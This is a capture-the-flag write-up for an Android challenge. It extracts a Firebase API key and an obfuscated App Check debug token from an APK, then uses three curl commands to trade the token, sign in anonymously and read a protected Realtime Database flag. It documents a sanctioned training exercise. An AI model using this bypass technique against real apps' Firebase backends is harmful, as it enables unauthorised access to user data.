# The Database – Writeup

**Category:** Android / Firebase  
**Difficulty:** Medium

---

## Challenge Overview

The APK embeds Firebase configuration inside its resources, revealing the following values:

```text
firebase_database_url = https://fam-ctf-default-rtdb.asia-southeast1.firebasedatabase.app
google_api_key = AIzaSyAes0IV3Hq3pN0oYmZJ1kfKl9vcvQEF2ww
```

Decompiling `MainActivity` shows that the application authenticates anonymously before reading the database.

```java
FirebaseAuth.getInstance().signInAnonymously();

FirebaseDatabase
    .getInstance("https://fam-ctf-default-rtdb.asia-southeast1.firebasedatabase.app")
    .getReference("flag")
    .addListenerForSingleValueEvent(...);
```

---

## Initial Enumeration

Attempting to access the Realtime Database directly results in permission errors.

```text
GET /.json
```

and

```text
GET /flag.json
```

both return:

```text
Permission denied
```

The challenge hint mentions that **identity is optional**, suggesting the application relies on **Firebase Anonymous Authentication** rather than traditional user accounts.

---

## App Check Analysis

The application initializes **Firebase App Check** using a custom debug provider.

Further reversing of `libfam.so` reveals an obfuscated debug token protected with a simple XOR routine.

After decoding the native function, the debug token is recovered:

```text
8F76557D-A35A-4B51-94D4-D0DF98D79B55
```

---

## Step 1 – Exchange the Debug Token

The recovered debug token can be exchanged for a valid Firebase App Check token.

```bash
curl -s -X POST \
'https://firebaseappcheck.googleapis.com/v1/projects/674578159678/apps/1:674578159678:android:775058d15777caf841996f:exchangeDebugToken' \
-H 'Content-Type: application/json' \
-H 'X-Goog-Api-Key: AIzaSyAes0IV3Hq3pN0oYmZJ1kfKl9vcvQEF2ww' \
--data '{"debug_token":"8F76557D-A35A-4B51-94D4-D0DF98D79B55"}'
```

Save the returned **App Check token**.

---

## Step 2 – Authenticate Anonymously

Obtain a Firebase Authentication ID token.

```bash
curl -s -X POST \
'https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=AIzaSyAes0IV3Hq3pN0oYmZJ1kfKl9vcvQEF2ww' \
-H 'Content-Type: application/json' \
--data '{"returnSecureToken":true}'
```

The response contains an **ID Token** (`idToken`).

---

## Step 3 – Read the Database

Use both the Firebase Authentication token and the App Check token to access the protected database.

```bash
curl -s \
'https://fam-ctf-default-rtdb.asia-southeast1.firebasedatabase.app/flag.json?auth=<ID_TOKEN>' \
-H 'X-Firebase-AppCheck: <APP_CHECK_TOKEN>'
```

The database returns the flag.

---

# Flag

```text
FAM{4n0n_4uth_1s_n0t_s3cur3_en0ugh}
```
